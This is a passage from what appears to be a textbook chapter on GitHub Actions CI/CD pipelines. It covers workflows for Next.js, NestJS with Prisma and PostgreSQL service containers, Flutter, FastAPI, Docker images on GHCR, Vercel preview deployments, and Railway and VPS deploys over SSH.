            ┌──► build  (next build, cached)
 quality ───┤
            └──► e2e    (build + playwright test)
```

`quality` is cheap and catches most mistakes in about a minute. `build` and `e2e` run in parallel only after it passes. The Playwright config starts the production server for the tests:

```typescript
// playwright.config.ts (excerpt)
import { defineConfig, devices } from '@playwright/test';

export default defineConfig({
  testDir: 'tests/e2e',
  forbidOnly: !!process.env.CI,           // a stray test.only fails CI
  retries: process.env.CI ? 2 : 0,        // retry flaky browser timing in CI only
  reporter: process.env.CI ? [['html', { open: 'never' }], ['github']] : 'list',
  use: { baseURL: 'http://localhost:3000', trace: 'on-first-retry' },
  projects: [{ name: 'chromium', use: { ...devices['Desktop Chrome'] } }],
  webServer: {
    command: 'npm run start',             // serve the build made in the previous step
    url: 'http://localhost:3000',
    reuseExistingServer: !process.env.CI,
  },
});
```

GitHub sets the environment variable `CI=true` on every runner, so tools can behave differently there: Playwright fails on `test.only`, Vitest and Jest run once instead of watching, and npm disables progress bars. The `github` reporter turns failed tests into **annotations** that appear on the right lines of the pull request's "Files changed" tab.

> **Common mistake:** Running `npx playwright install` without `--with-deps` on a fresh runner. The browser downloads, but it cannot start because Linux system libraries are missing, and the error ("browserType.launch: Host system is missing dependencies") appears only when the first test runs. Use `--with-deps`, and install only the browsers your config actually uses.

> **Tip:** Vercel builds the portfolio on its own servers anyway (section 34.21). The CI `build` job is still worth its two minutes: it runs on **every pull request**, before the merge, and it is the check you mark as required. Vercel's build then becomes a deploy step that you already know will succeed.

> **In one line:** For Next.js, run format, lint, type-check and unit tests first, then build (with `.next/cache` cached) and Playwright tests in parallel, uploading the report even when tests fail.

## 34.17 Workflow: NestJS with PostgreSQL and Prisma 7

The BloodBridge API needs a real PostgreSQL for its e2e tests and a real Redis for its queues (Chapter 24). In CI, these come from **service containers**.

### Service containers

A **service container** is a Docker container that GitHub starts next to your job and stops when the job ends. It is the CI version of the `docker-compose.test.yml` from Chapter 24.

```yaml
services:
  postgres:
    image: postgres:17
    env:                                   # configures the official image
      POSTGRES_USER: test
      POSTGRES_PASSWORD: test
      POSTGRES_DB: bloodbridge_test
    ports:
      - 5433:5432                          # runner port 5433 → container port 5432
    options: >-                            # extra docker run flags
      --health-cmd "pg_isready -U test -d bloodbridge_test"
      --health-interval 5s
      --health-timeout 5s
      --health-retries 10
```

| Field | Meaning |
|---|---|
| `image` | Any public image (or a private one with `credentials:`) |
| `env` | Environment variables for the container, here the official PostgreSQL image's settings |
| `ports` | Publishes the container port on the runner, so your steps reach it at `localhost:5433` |
| `options` | Extra `docker run` flags. The `--health-*` flags make GitHub **wait until PostgreSQL is ready** before your first step runs |

> **Note:** Service containers need a **Linux** runner. When the job itself runs directly on the runner (the normal case), you reach services through `localhost` and the published port. When the job runs inside a container (`container:` key), you reach them by the service name instead (`postgres:5432`), as in Docker Compose (Chapter 33).

The ports match `.env.test` from Chapter 24 (`localhost:5433` for PostgreSQL, `localhost:6380` for Redis), so the same `npm run test:e2e` works on your laptop and in CI.

### The workflow

```yaml
# .github/workflows/api.yml
name: API CI

on:
  pull_request:
    paths: ['apps/api/**', '.github/workflows/api.yml']
  push:
    branches: [main]
    paths: ['apps/api/**', '.github/workflows/api.yml']

permissions:
  contents: read

concurrency:
  group: api-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

defaults:
  run:
    shell: bash
    working-directory: apps/api

jobs:
  test:
    name: Lint, unit, migrations, e2e
    runs-on: ubuntu-latest
    timeout-minutes: 20

    services:
      postgres:
        image: postgres:17
        env:
          POSTGRES_USER: test
          POSTGRES_PASSWORD: test
          POSTGRES_DB: bloodbridge_test
        ports: ['5433:5432']
        options: >-
          --health-cmd "pg_isready -U test -d bloodbridge_test"
          --health-interval 5s --health-timeout 5s --health-retries 10
      redis:
        image: redis:7-alpine
        ports: ['6380:6379']
        options: >-
          --health-cmd "redis-cli ping"
          --health-interval 5s --health-timeout 3s --health-retries 10

    env:
      # Throwaway values for throwaway containers: not secrets.
      # Needed from the first step, because "npm ci" runs "prisma generate" (postinstall)
      # and prisma.config.ts reads DATABASE_URL with env().
      DATABASE_URL: postgresql://test:test@localhost:5433/bloodbridge_test
      REDIS_URL: redis://localhost:6380
      NODE_ENV: test

    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false

      - uses: actions/setup-node@v7
        with:
          node-version-file: apps/api/.nvmrc
          cache: npm
          cache-dependency-path: apps/api/package-lock.json

      - name: Install (also runs prisma generate)
        run: npm ci

      - name: Check the Prisma CLI is version 7
        run: npx prisma --version | grep -E '^prisma +: 7\.'

      - name: Validate and format-check the schema
        run: |
          npx prisma validate
          npx prisma format --check

      - run: npm run lint
      - name: Type-check (including test files)
        run: npx tsc --noEmit -p tsconfig.json
      - name: Unit tests with coverage
        run: npm run test:cov -- --ci

      - name: Apply all migrations to the empty database
        run: npx prisma migrate deploy

      - name: Fail if schema.prisma has changes without a migration
        run: |
          set +e
          npx prisma migrate diff \
            --from-config-datasource \
            --to-schema prisma/schema.prisma \
            --exit-code
          code=$?
          if [ "$code" -eq 2 ]; then
            echo "::error file=apps/api/prisma/schema.prisma::Schema changed without a migration." \
              "Run 'npx prisma migrate dev --name <change>' and commit the migration folder."
          fi
          exit "$code"

      - name: End-to-end tests (supertest against the real database)
        run: npm run test:e2e -- --ci

      - name: Build
        run: npm run build

      - name: Upload coverage
        if: ${{ !cancelled() }}
        uses: actions/upload-artifact@v7
        with:
          name: api-coverage
          path: apps/api/coverage/
          retention-days: 7
```

What each Prisma step protects you from:

| Step | Catches |
|---|---|
| `npm ci` → `postinstall: prisma generate` | A schema that does not generate; the generated client is never committed (Chapter 31), so CI always builds it fresh |
| `prisma --version` check | Someone installed `prisma@latest`, which is now Prisma 8 and does not understand a Prisma 7 project (Chapter 31) |
| `prisma validate` / `format --check` | Schema syntax errors and unformatted schemas |
| `migrate deploy` on an empty database | Migrations that do not apply cleanly in order: a missing migration, a hand-edited SQL typo, an extension that is not created |
| `migrate diff --exit-code` | A developer changed `schema.prisma` but forgot to run `migrate dev` and commit the migration. Exit code 2 means "different" |
| e2e tests | SQL that compiles but returns wrong data; constraints and cascades that behave differently from what the code expects |

Because `pretest:e2e` (Chapter 24) also runs `prisma migrate deploy`, the e2e step would apply migrations by itself. Running `migrate deploy` as its own step anyway makes a migration failure show up as a clearly named red step instead of a confusing test failure.

> **Difference:** **service containers vs Testcontainers vs a shared test database.** **Service containers** are declared in the workflow and start before the job: simple, fast, and the same for every test file. **Testcontainers** (a library for Node, Python, Java and others) starts containers from inside the test code, so each test suite can get its own fresh database, and the same code works locally without Compose. A **shared, long-lived test database** on a server is the worst option: runs interfere with each other and leftover data makes tests flaky.

> **Warning:** The CI database URL is safe to write in the YAML because the container exists only for this job and holds fake data. A **real** database URL (staging or production) must never appear in a workflow file or in a test job. The `resetDatabase()` helper from Chapter 31 truncates whatever `DATABASE_URL` points to; keep its "refuse unless the URL contains `_test`" guard.

> **Common mistake:** Waiting for PostgreSQL with `sleep 10`. Sometimes it is ready in 2 seconds and you waste 8; sometimes the runner is slow and 10 is not enough, and the first test fails with `ECONNREFUSED 127.0.0.1:5433`. Use `--health-cmd` in `options`, which makes GitHub wait for the container to report healthy.

> **Real-world example:** A BloodBridge contributor added a `lastDonatedAt` field to the `Donor` model for the 90-day cooldown, ran `npx prisma db push` locally because it was quicker, and opened a pull request. Every test passed on her laptop. In CI, the `migrate diff --exit-code` step failed with "schema.prisma differs from the migrations": there was no migration, so production would have started without the column and crashed on the first query. She ran `npx prisma migrate dev --name add_last_donated_at`, committed the folder, and the check turned green.

> **In one line:** For NestJS and Prisma 7, start PostgreSQL and Redis as health-checked service containers, install with `npm ci` (which generates the client), check the Prisma major version, apply migrations with `migrate deploy`, fail on schema changes without a migration, then run unit and e2e tests and build.

## 34.18 Workflow: Flutter

Chapter 21 showed a first Flutter pipeline. Here is the complete version for the BloodBridge app, with current action versions, a pull-request APK for testers, and a signed App Bundle on version tags.

Pin the Flutter version in `pubspec.yaml`, so the app, your laptop (via FVM, if you use it) and CI agree:

```yaml
# pubspec.yaml (excerpt)
version: 1.4.0+12
environment:
  sdk: ^3.9.0
  flutter: 3.47.9            # exact version: flutter-action reads it in CI
```

```yaml
# .github/workflows/mobile.yml
name: Mobile CI

on:
  pull_request:
    paths: ['apps/mobile/**', '.github/workflows/mobile.yml']
  push:
    branches: [main]
    paths: ['apps/mobile/**', '.github/workflows/mobile.yml']
    tags: ['mobile-v*']        # mobile-v1.4.0 builds a signed release

permissions:
  contents: read

concurrency:
  group: mobile-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

defaults:
  run:
    shell: bash
    working-directory: apps/mobile

jobs:
  analyze-test:
    name: Format, analyze, test
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: true                   # Flutter SDK
          pub-cache: true               # ~/.pub-cache
      - run: flutter pub get --enforce-lockfile
      - name: Code generation (freezed, json_serializable, riverpod)
        run: dart run build_runner build --delete-conflicting-outputs
      - run: dart format --output=none --set-exit-if-changed lib test
      - run: flutter analyze --fatal-infos
      - run: flutter test --coverage
      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: flutter-coverage
          path: apps/mobile/coverage/lcov.info

  apk-preview:
    name: Debug APK for testers
    if: github.event_name == 'pull_request'
    needs: analyze-test
    runs-on: ubuntu-latest
    timeout-minutes: 25
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '17'
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: true
      - run: flutter pub get --enforce-lockfile
      - run: dart run build_runner build --delete-conflicting-outputs
      - name: Build a staging APK
        run: >
          flutter build apk --debug --flavor staging
          --dart-define=API_URL=${{ vars.STAGING_API_URL }}
      - uses: actions/upload-artifact@v7
        with:
          # archive: false uploads the .apk itself, not a zip. The artifact is then
          # named after the file (app-staging-debug.apk) and "name" is ignored.
          path: apps/mobile/build/app/outputs/flutter-apk/app-staging-debug.apk
          archive: false
          retention-days: 7

  android-release:
    name: Signed App Bundle
    if: startsWith(github.ref, 'refs/tags/mobile-v')
    needs: analyze-test
    runs-on: ubuntu-latest
    timeout-minutes: 30
    environment: play-store            # protected: secrets only after approval
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '17'
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: false                 # no shared cache in a job with signing keys
      - run: flutter pub get --enforce-lockfile
      - run: dart run build_runner build --delete-conflicting-outputs

      - name: Restore the upload keystore
        env:
          KEYSTORE_BASE64: ${{ secrets.ANDROID_KEYSTORE_BASE64 }}
          KEY_PROPERTIES: ${{ secrets.ANDROID_KEY_PROPERTIES }}
        run: |
          echo "$KEYSTORE_BASE64" | base64 --decode > android/app/upload.jks
          echo "$KEY_PROPERTIES" > android/key.properties

      - name: Build the AAB
        env:
          MAPS_API_KEY: ${{ secrets.MAPS_API_KEY }}
        run: >
          flutter build appbundle --release --flavor prod
          --build-number=${{ github.run_number }}
          --dart-define=API_URL=${{ vars.PROD_API_URL }}
          --obfuscate --split-debug-info=build/symbols

      - name: Remove the keystore from the runner
        if: always()
        run: rm -f android/app/upload.jks android/key.properties

      - uses: actions/upload-artifact@v7
        with:
          name: app-prod-release-aab
          path: apps/mobile/build/app/outputs/bundle/prodRelease/app-prod-release.aab
      - uses: actions/upload-artifact@v7
        with:
          name: debug-symbols
          path: apps/mobile/build/symbols/
```

Notes on the important lines:

- **`--enforce-lockfile`** makes `pub get` fail if `pubspec.lock` does not satisfy `pubspec.yaml`, the Flutter equivalent of `npm ci`. Commit `pubspec.lock` for apps.
- **`build_runner`** must run in CI if generated files (`*.g.dart`, `*.freezed.dart`) are not committed. Some teams commit them to save time; then CI should check they are up to date.
- **`--fatal-infos`** makes even "info" lints fail the build. Choose the level your team agrees on and keep `main` at zero warnings.
- **`--build-number=${{ github.run_number }}`** gives every build a higher version code automatically. Google Play rejects an upload whose version code is not higher than the last one.
- The release job uses an **environment** (`play-store`), so the keystore secrets are released only after your approval, and only for tags.

> **Difference:** **APK vs AAB in CI.** An **APK** is a ready-to-install Android package; a debug APK from a pull request can be downloaded from the run page and installed on a tester's phone. An **AAB** (Android App Bundle) is what Google Play requires for uploads; Play generates optimised APKs from it for each device. CI builds APKs for people and AABs for the store.

> **Note:** iOS builds need a `macos-latest` runner (Xcode exists only on macOS), plus the signing certificate and provisioning profile stored as secrets; **fastlane** `match` is the common tool to manage them. macOS minutes cost much more than Linux minutes on private repositories, so run iOS builds only on release tags, and run tests and analysis on Linux.

> **In one line:** For Flutter, read the exact SDK version from `pubspec.yaml`, run `pub get --enforce-lockfile`, code generation, format, analyze and test on Linux, upload debug APKs for pull requests, and build signed, numbered App Bundles only on tags in a protected environment.

## 34.19 Workflow: FastAPI with pytest

ScamShield AI's API is Python with **uv** (Chapter 26). The pipeline follows the same pattern: install exactly the lock file, run the static checks, run the tests.

```yaml
# .github/workflows/scamshield-api.yml
name: ScamShield API CI

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: scamshield-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    env:
      UV_FROZEN: '1'                       # every uv command uses uv.lock as-is
      OPENAI_API_KEY: sk-test-not-a-real-key   # tests mock OpenAI; never call it from CI
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false

      - name: Install uv
        uses: astral-sh/setup-uv@v10.3.3   # full version: this action has no v10 tag
        with:
          enable-cache: true               # caches uv's download cache

      - name: Install Python and dependencies
        run: uv sync --all-groups          # reads .python-version; installs dev tools too

      - run: uv run ruff format --check .
      - run: uv run ruff check --output-format=github .   # annotations on the PR
      - run: uv run mypy app
      - name: Tests
        run: uv run pytest -q --junitxml=reports/junit.xml --cov=app --cov-report=xml

      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: pytest-reports
          path: |
            reports/
            coverage.xml
```

The tests use FastAPI's `TestClient` and replace the OpenAI client with a fake through dependency overrides (Chapter 26), so they are fast, free and deterministic:

```python
# tests/test_classify.py
from fastapi.testclient import TestClient

from app.main import app
from app.llm import get_classifier          # the dependency the route uses


class FakeClassifier:
    async def classify(self, text: str) -> dict:
        # Deterministic answer: no network, no cost, no API key needed
        is_scam = "prize" in text.lower() or "inaam" in text.lower()
        return {"verdict": "scam" if is_scam else "safe", "confidence": 0.99}


app.dependency_overrides[get_classifier] = lambda: FakeClassifier()
client = TestClient(app)


def test_detects_prize_scam_in_roman_urdu():
    res = client.post("/v1/classify", json={"text": "Mubarak! Aap ka inaam nikla hai"})
    assert res.status_code == 200
    assert res.json()["verdict"] == "scam"


def test_rejects_empty_text():
    res = client.post("/v1/classify", json={"text": ""})
    assert res.status_code == 422          # Pydantic validation error
```

If you prefer plain pip, replace the uv steps with `actions/setup-python@v7` (`python-version-file: .python-version`, `cache: pip`) and `pip install -r requirements.txt -r requirements-dev.txt`.

> **Common mistake:** Calling the real OpenAI API from CI tests "to make sure it works". Every pull request then costs money, tests fail when the API is slow or rate-limited, model answers change over time, and your API key has to be a secret available to the test job. Mock the model in unit tests. Check real model behaviour with a separate, scheduled **evaluation** workflow that has its own small budget (Volume 2, Chapter 9).

> **Real-world example:** ScamShield AI's prompt and Urdu/English examples live in the repository. A scheduled workflow runs every Monday: it sends 50 labelled messages from a fixed evaluation set to the real model, compares the verdicts with the labels, writes precision and recall to the step summary, and fails if recall drops below the agreed threshold. Normal pull request CI never touches the API.

> **In one line:** For FastAPI, install with `uv sync` from the frozen lock file, run ruff, mypy and pytest with reports, and replace the OpenAI client with a fake so CI is fast, free and deterministic.

## 34.20 Building and pushing Docker images to GHCR

Chapter 33 (section 33.20) showed the basic Docker workflow: log in to GitHub Container Registry (GHCR), test inside the `test` stage, compute tags with `docker/metadata-action` and push the `runtime` stage. This section turns it into the **package** stage of a real pipeline: one image per commit, tagged so humans and servers can find it, signed with provenance, and handed to the deploy jobs by its **digest**.

> **The problem it solved:** Before registries and CI built images, teams deployed by copying source code to a server and running `npm install` and `npm run build` there. Every server could end up with slightly different packages, a failed build took the live site down, and nobody could say exactly which code was running. Building one immutable image in CI and pushing it to a registry means production runs exactly the bytes that passed the tests, and rolling back means starting the previous image.

### The tag strategy

One image usually carries several tags. `docker/metadata-action` computes them from the event:

| Rule in `tags:` | Event | Tag produced |
|---|---|---|
| `type=sha` | Any push | `sha-3f9c2ab` (short commit SHA) |
| `type=ref,event=branch` | Push to `main` | `main` |
| `type=ref,event=pr` | Pull request #42 | `pr-42` |
| `type=semver,pattern={{version}}` | Tag `v1.4.0` | `1.4.0` |
| `type=semver,pattern={{major}}.{{minor}}` | Tag `v1.4.0` | `1.4` |
| `type=raw,value=latest,enable={{is_default_branch}}` | Push to the default branch | `latest` |

The SHA tag is the one deploys use. `main` and `latest` are convenient for humans but move with every merge, so a server that runs `latest` cannot tell you which code it has (Chapter 33).

### The workflow

```yaml
# .github/workflows/image.yml
name: API image

on:
  push:
    branches: [main]
    tags: ['v*']
  workflow_dispatch:

permissions:
  contents: read

env:
  IMAGE: ghcr.io/${{ github.repository_owner }}/nox-api   # must be lowercase

jobs:
  image:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    permissions:
      contents: read
      packages: write          # push to ghcr.io
      id-token: write          # needed to sign the attestation
      attestations: write      # store the attestation
    outputs:
      digest: ${{ steps.push.outputs.digest }}
      tag: ${{ steps.meta.outputs.version }}
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false

      - uses: docker/setup-buildx-action@v4

      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}

      - name: Run lint and tests inside the test stage
        uses: docker/build-push-action@v7
        with:
          context: apps/api
          target: test
          cache-from: type=gha,scope=nox-api
          cache-to: type=gha,scope=nox-api,mode=max

      - id: meta
        uses: docker/metadata-action@v6
        with:
          images: ${{ env.IMAGE }}
          tags: |
            type=sha
            type=ref,event=branch
            type=semver,pattern={{version}}
            type=semver,pattern={{major}}.{{minor}}

      - name: Build and push the runtime image
        id: push
        uses: docker/build-push-action@v7
        with:
          context: apps/api
          target: runtime
          platforms: linux/amd64
          push: true
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha,scope=nox-api
          build-args: |
            GIT_SHA=${{ github.sha }}

      - name: Attest build provenance
        uses: actions/attest-build-provenance@v4
        with:
          subject-name: ${{ env.IMAGE }}
          subject-digest: ${{ steps.push.outputs.digest }}
          push-to-registry: true

      - name: Summary
        run: |
          echo "### Image pushed" >> "$GITHUB_STEP_SUMMARY"
          echo "- Tags: ${{ steps.meta.outputs.tags }}" >> "$GITHUB_STEP_SUMMARY"
          echo "- Digest: \`${{ steps.push.outputs.digest }}\`" >> "$GITHUB_STEP_SUMMARY"
```

New pieces compared with Chapter 33:

- **`scope=nox-api`** on the `gha` cache keeps the API image's layers separate from other images built in the same repository. Without a scope, two images overwrite each other's cache.
- The second build has `cache-from` but no `cache-to`: the test stage already exported every shared layer, so exporting again only costs time.
- **`build-args: GIT_SHA=...`** lets the Dockerfile bake the commit into the image (`ARG GIT_SHA` then `ENV GIT_SHA=$GIT_SHA`), so the `/health` endpoint can report which commit is running.
- **`steps.push.outputs.digest`** is the `sha256:...` content hash of the pushed image. Deploy jobs that use the digest run exactly this image, even if someone pushes a new image under the same tag.
- **`attest-build-provenance`** creates a signed statement: "this image digest was built by this workflow, from this commit, in this repository". Anyone can check it.

```bash
# Check that an image really came from your workflow
gh attestation verify oci://ghcr.io/willaye/nox-api:sha-3f9c2ab --owner willaye

# See what the tags point to
docker buildx imagetools inspect ghcr.io/willaye/nox-api:main
```

> **Difference:** **tag vs digest when deploying.** A **tag** (`sha-3f9c2ab`, `1.4.0`) is a readable name that can be moved to another image by a later push. A **digest** (`sha256:9b1e...`) is the hash of the image content and can never point to anything else. SHA tags are fine for most deploys because nobody re-pushes them; the digest is the strict choice for production and the value attestations are tied to.

> **Common mistake:** Building the image name from `${{ github.repository }}` when the owner or repository has capital letters (`Willaye/NOX`). Registry names must be lowercase, so the push fails with "repository name must be lowercase". Use a lowercase name you type yourself, or lowercase it in a step (`echo "IMAGE=${IMAGE,,}" >> "$GITHUB_ENV"` in Bash).

> **Note:** A package pushed to GHCR from a personal account starts **private**. Change its visibility, and link it to the repository, under the package's **Package settings**. The `org.opencontainers.image.source` label that `metadata-action` adds links it automatically, so the repository's workflows keep access to it.

> **Real-world example:** **Pillpoint** builds two images from one repository, `pillpoint-api` (NestJS) and `pillpoint-web` (Next.js standalone output from Chapter 33). A matrix with `include` entries (`name`, `context`) builds both in parallel, each with its own cache `scope`. Pull requests build both images without pushing (`push: false`), so a broken Dockerfile is caught before the merge.

> **In one line:** Build once per commit, run the tests inside the image, push with a SHA tag plus readable tags, attest the digest, and give deploy jobs the digest so they run exactly what was tested.

> **Looking ahead:** Signed build attestations are moving from a security extra toward a deploy requirement. Frameworks such as **SLSA** (Supply-chain Levels for Software Artifacts) describe how far a consumer can trust a build, and Kubernetes admission controllers can already refuse images without a valid signature. Expect cloud platforms and package registries to verify provenance automatically, and expect customers to ask their suppliers for it. What to learn now: make `gh attestation verify` part of your deploy job, so that a deploy fails if the image did not come from your own workflow.

## 34.21 Deploying to Vercel, and preview deployments

### Two ways to deploy to Vercel

The portfolio and the Pillpoint web app run on **Vercel**, the company behind Next.js. Vercel offers two deployment paths:

| Path | How it works | Choose it when |
|---|---|---|
| **Git integration** | Vercel watches the repository. Every push builds on Vercel; pushes to `main` go to production, other branches get a **preview URL** | Small projects; you are happy to let Vercel build and deploy |
| **Vercel CLI from Actions** | Your workflow builds with `vercel build` and uploads with `vercel deploy --prebuilt` | You want the deploy to wait for your tests, to use the build that CI made, or to deploy in the same pipeline as the API |

With the Git integration, add Vercel's check to the required checks (section 34.26) and you are done. The rest of this section shows the CLI path, because it gives you full control.

### One-time setup

```bash
npm i -g vercel
vercel login
vercel link                      # creates .vercel/project.json with orgId and projectId
cat .vercel/project.json         # copy both IDs into GitHub variables
gh variable set VERCEL_ORG_ID --body "team_xxxxxxxx"
gh variable set VERCEL_PROJECT_ID --body "prj_xxxxxxxx"
gh secret set VERCEL_TOKEN       # create the token in Vercel → Account Settings → Tokens
```

To stop Vercel building the same commit a second time, turn off its automatic Git deployments:

```json
{
  "$schema": "https://openapi.vercel.sh/vercel.json",
  "git": { "deploymentEnabled": false }
}
```

### The deploy workflow

```yaml
# .github/workflows/web-deploy.yml
name: Web deploy

on:
  push:
    branches: [main]
  pull_request:
    types: [opened, synchronize, reopened]

permissions:
  contents: read

env:
  VERCEL_ORG_ID: ${{ vars.VERCEL_ORG_ID }}
  VERCEL_PROJECT_ID: ${{ vars.VERCEL_PROJECT_ID }}

jobs:
  deploy:
    # Fork PRs have no secrets: skip them instead of failing
    if: >-
      github.event_name == 'push' ||
      github.event.pull_request.head.repo.full_name == github.repository
    runs-on: ubuntu-latest
    timeout-minutes: 15
    permissions:
      contents: read
      pull-requests: write                 # to comment the preview URL
    environment:
      name: ${{ github.event_name == 'push' && 'production' || 'preview' }}
      url: ${{ steps.deploy.outputs.url }}
    concurrency:
      group: vercel-${{ github.ref }}
      cancel-in-progress: ${{ github.event_name == 'pull_request' }}
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-node@v7
        with:
          node-version-file: .nvmrc
          package-manager-cache: false     # privileged job: no shared cache
      - run: npm i -g vercel

      - name: Pull Vercel settings and environment variables
        env:
          VERCEL_TOKEN: ${{ secrets.VERCEL_TOKEN }}
          TARGET: ${{ github.event_name == 'push' && 'production' || 'preview' }}
        run: vercel pull --yes --environment="$TARGET" --token="$VERCEL_TOKEN"

      - name: Build
        env:
          VERCEL_TOKEN: ${{ secrets.VERCEL_TOKEN }}
          PROD_FLAG: ${{ github.event_name == 'push' && '--prod' || '' }}
        run: vercel build $PROD_FLAG --token="$VERCEL_TOKEN"

      - name: Deploy the prebuilt output
        id: deploy
        env:
          VERCEL_TOKEN: ${{ secrets.VERCEL_TOKEN }}
          PROD_FLAG: ${{ github.event_name == 'push' && '--prod' || '' }}
        run: |
          url="$(vercel deploy --prebuilt $PROD_FLAG --token="$VERCEL_TOKEN")"
          echo "url=$url" >> "$GITHUB_OUTPUT"

      - name: Comment the preview URL on the pull request
        if: github.event_name == 'pull_request'
        env:
          GH_TOKEN: ${{ github.token }}
          URL: ${{ steps.deploy.outputs.url }}
          PR: ${{ github.event.pull_request.number }}
        # "| " block: a plain value containing ": " would break the YAML mapping
        run: |
          gh pr comment "$PR" --repo "$GITHUB_REPOSITORY" --body "Preview: $URL"
```

How the three commands fit together:

```text
vercel pull     downloads project settings + env vars for the target
                into .vercel/ (never commit this folder)
     │
     ▼
vercel build    runs next build in Vercel's format, output in
                .vercel/output/
     │
     ▼
vercel deploy   uploads .vercel/output/ (no rebuild on Vercel's side)
--prebuilt      and prints the deployment URL on stdout
```

`$PROD_FLAG` is deliberately unquoted: when it is empty, Bash passes no argument at all, while `"$PROD_FLAG"` would pass an empty string.

### Preview deployments

A **preview deployment** is a temporary copy of the app built from a pull request, at its own URL. Reviewers click the link and test the change on a real phone instead of reading the diff and imagining it.

> **The problem it solved:** Teams used to share one "staging" server. Two pull requests deployed to it in turn, overwrote each other, and nobody knew which version they were testing. Netlify and Vercel popularised a preview URL for every branch in the late 2010s, and the idea spread to back-end platforms as "PR environments".

Previews for the front end are easy; previews for the **back end** need three decisions:

| Question | Simple answer | Better answer |
|---|---|---|
| Which API does the preview call? | The shared staging API | A per-PR API (Railway PR environments, or a container on a preview server) |
| Which database? | The staging database (never production) | A per-PR database: a branch on a provider that supports database branching, or a fresh container seeded with test data |
| How is it cleaned up? | Expire after N days | A workflow on `pull_request: types: [closed]` that deletes it |

```yaml
# .github/workflows/preview-cleanup.yml
name: Preview cleanup
on:
  pull_request:
    types: [closed]
permissions:
  contents: read
jobs:
  cleanup:
    runs-on: ubuntu-latest
    steps:
      - env:
          PR: ${{ github.event.pull_request.number }}
        run: echo "Delete preview resources for pr-$PR here (API container, database branch)"
```

> **Difference:** **preview vs staging vs production.** A **preview** belongs to one pull request, lives for days and is thrown away. **Staging** is a long-lived copy of production that receives every merge to `main`, with realistic but fake data; it is the last check before release. **Production** serves real users and real data. Previews answer "does this change look right?", staging answers "does `main` work as a whole?".

> **Warning:** A preview must never use production secrets or the production database. Preview URLs are public by default and the code in them has not been reviewed yet. Give the `preview` environment its own, low-privilege secrets, and turn on Vercel's deployment protection if previews should not be visible to the public.

> **Common mistake:** Running the deploy job for pull requests from forks. Forks get no secrets, so `vercel pull` fails with "No existing credentials found" and the PR shows a red cross that the contributor cannot fix. Skip the job with the `head.repo.full_name == github.repository` condition shown above.

> **In one line:** Use Vercel's Git integration for simple projects, or `vercel pull`, `vercel build` and `vercel deploy --prebuilt` from Actions to deploy only after CI passes, and give every same-repository pull request its own preview URL with its own low-privilege data.

## 34.22 Deploying to Railway and to a VPS over SSH

### Railway

**Railway** runs containers and databases for you: you connect a repository or push an image, and it handles servers, TLS and logs (Chapter 35). Like Vercel, it has two paths:

- **Git integration.** Railway builds and deploys on every push to the connected branch. Turn on the service's option to wait for GitHub checks to pass before deploying, so a red CI run never reaches users.
- **Railway CLI from Actions.** The workflow uploads the code and Railway builds and deploys it.

```yaml
# .github/workflows/railway.yml (job excerpt)
  deploy-railway:
    needs: test
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    environment: production
    concurrency:
      group: railway-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - run: npm i -g @railway/cli
      - name: Deploy the API service
        env:
          RAILWAY_TOKEN: ${{ secrets.RAILWAY_TOKEN }}   # a project token for one environment
        run: railway up --service api --detach
```

`RAILWAY_TOKEN` holds a **project token**, created in the Railway project's settings and limited to one project and environment. `--detach` returns as soon as the upload is accepted instead of streaming the build logs; drop it if you want the job to wait and fail when Railway's build fails.

### A VPS over SSH

NOX runs on a **VPS** (a rented virtual server) with Docker Compose (Chapter 33). The pipeline pushes the image to GHCR, then logs in to the server over SSH and tells it to pull and restart.

```text
 GitHub runner                           VPS (nox-prod)
 ┌──────────────────────┐   SSH key    ┌───────────────────────────┐
 │ image pushed to GHCR │ ───────────► │ /srv/nox/deploy.sh <tag>  │
 │ ssh deploy@nox-prod  │              │  docker compose pull api  │
 │   "deploy sha-3f9c"  │              │  migrate, up -d --wait    │
 └──────────────────────┘              └─────────────┬─────────────┘
                                                     │ pulls
                                       ghcr.io/willaye/nox-api:sha-3f9c
```

#### Prepare the server once

```bash
# On your laptop: a key pair used ONLY by CI for this server
ssh-keygen -t ed25519 -C "github-actions-nox" -f ~/.ssh/nox_deploy -N ""

# On the server: a deploy user that can run docker but cannot sudo
sudo adduser --disabled-password --gecos "" deploy
sudo usermod -aG docker deploy
sudo mkdir -p /home/deploy/.ssh
sudo nano /home/deploy/.ssh/authorized_keys      # paste the line below

# Record the server's host key for CI (run from a trusted network)
ssh-keyscan -t ed25519 nox-prod.example.pk > nox_known_hosts
```

The `authorized_keys` line restricts the key to one command, and `restrict` turns off port forwarding, agent forwarding and terminals for it:

```text
command="/srv/nox/deploy.sh",restrict ssh-ed25519 AAAA... github-actions-nox
```

